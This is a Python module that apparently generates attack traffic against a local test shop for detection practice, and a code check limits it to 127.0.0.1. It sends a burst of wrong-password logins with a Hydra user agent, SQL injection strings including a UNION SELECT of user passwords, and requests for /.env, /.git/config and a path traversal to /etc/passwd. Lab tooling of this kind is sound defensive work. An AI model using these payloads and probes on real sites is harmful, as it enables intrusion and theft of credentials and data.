"""Red-style attacks on the test shop, from this PC to this PC (127.0.0.1 only).

Three steps, each a thing a real attacker does to a web shop:

1. ``bruteforce``: 25 sign-in attempts on one account with wrong passwords,
   inside a minute, with a password-guessing tool's user agent;
2. ``sqli``: SQL injection in the search box (tautology and UNION SELECT);
3. ``probe``: forced browsing for secrets (``/.env``, ``/.git/config``) and
   a path traversal.

The target is fixed to 127.0.0.1; this module refuses any other host.
"""
from __future__ import annotations

import base64
import secrets
import time
import urllib.error
import urllib.parse
import urllib.request
from typing import Callable

from .site import HOST, PORT

UA_TOOL = "Mozilla/5.0 (Hydra)"
UA_SQLMAP = "sqlmap/1.8.2#stable (https://sqlmap.org)"
STEPS = ("bruteforce", "sqli", "probe")


def _req(base: str, method: str, path: str, ua: str, auth: tuple[str, str] | None = None) -> int:
    req = urllib.request.Request(base + path, method=method, data=b"" if method == "POST" else None)
    req.add_header("User-Agent", ua)
    if auth:
        req.add_header("Authorization", "Basic " + base64.b64encode(f"{auth[0]}:{auth[1]}".encode()).decode())
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.status
    except urllib.error.HTTPError as exc:
        return exc.code


def run(steps=STEPS, user: str = "alice", tries: int = 25, host: str = HOST, port: int = PORT,
        log: Callable[[str], None] = print) -> dict[str, list[int]]:
    if host not in ("127.0.0.1", "localhost"):
        raise ValueError("the local attack only targets the test shop on 127.0.0.1")
    base = f"http://{host}:{port}"
    out: dict[str, list[int]] = {}
    if "bruteforce" in steps:
        codes = [_req(base, "POST", "/login", UA_TOOL, (user, "guess-" + secrets.token_hex(3))) for _ in range(tries)]
        out["bruteforce"] = codes
        log(f"bruteforce: {tries} wrong passwords for {user} -> {sorted(set(codes))}")
    if "sqli" in steps:
        qs = ["' OR '1'='1", "1' UNION SELECT username,password FROM users--", "1 AND SLEEP(5)"]
        codes = [_req(base, "GET", "/search?q=" + urllib.parse.quote(q, safe=""), UA_SQLMAP) for q in qs]
        out["sqli"] = codes
        log(f"sqli: {len(qs)} injection probes in the search box -> {sorted(set(codes))}")
    if "probe" in steps:
        paths = ["/.env", "/.git/config", "/backup.zip", "/search?q=../../../../etc/passwd"]
        codes = [_req(base, "GET", p, UA_TOOL) for p in paths]
        out["probe"] = codes
        log(f"probe: {len(paths)} requests for secrets and a path traversal -> {sorted(set(codes))}")
        time.sleep(0.1)
    return out
